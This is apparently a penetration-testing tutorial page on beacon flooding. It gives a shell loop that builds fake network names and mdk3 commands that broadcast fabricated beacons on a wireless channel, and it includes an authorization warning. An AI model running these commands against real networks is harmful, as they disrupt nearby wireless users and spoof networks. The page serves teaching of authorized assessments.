---
description: Analyze the effects of beacon flooding during a scoped wireless assessment.
icon: signal
---

# Beacon Flood Mode Attack

Access points broadcast beacon frames to advertise wireless networks. Clients use these frames to discover available networks and connect.

A beacon flood broadcasts many fabricated beacon frames on a channel. These frames can advertise multiple network names and consume airtime.

{% hint style="warning" %}
Before running beacon-flood tests, confirm the target channel, affected devices, authorization, and recovery window. The technique can disrupt nearby wireless networks.
{% endhint %}

### Create a network-name list

Create a text file containing test network names:

{% code overflow="wrap" %}
```bash
for i in $(seq 1 10); do echo "whoami$i" >> whoami.txt ;done
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{D0129F22-A742-423B-A387-175DB8E3B4D1}.png" alt=""><figcaption></figcaption></figure>

### Broadcast test beacons on a channel

Use `mdk3` to advertise the test network names on channel 4:

{% code overflow="wrap" %}
```bash
mdk3 wlan0mon b -f whoami.txt -a -s 1000 -c 4
```
{% endcode %}

The advertised test networks appear in the client’s available-network list.

<figure><img src="../../../.gitbook/assets/WhatsApp Image 2026-08-06 at 9.37.40 PM.jpeg" alt="" width="370"><figcaption></figcaption></figure>

### Broadcast without a name list

You can also run the test without specifying a network-name file:

{% code overflow="wrap" %}
```bash
mdk3 wlan0mon b -c 4
```
{% endcode %}

<figure><img src="../../../.gitbook/assets/{9F8C417E-AB1B-4DDE-84A7-8B1E9DE4459A}.png" alt=""><figcaption></figcaption></figure>
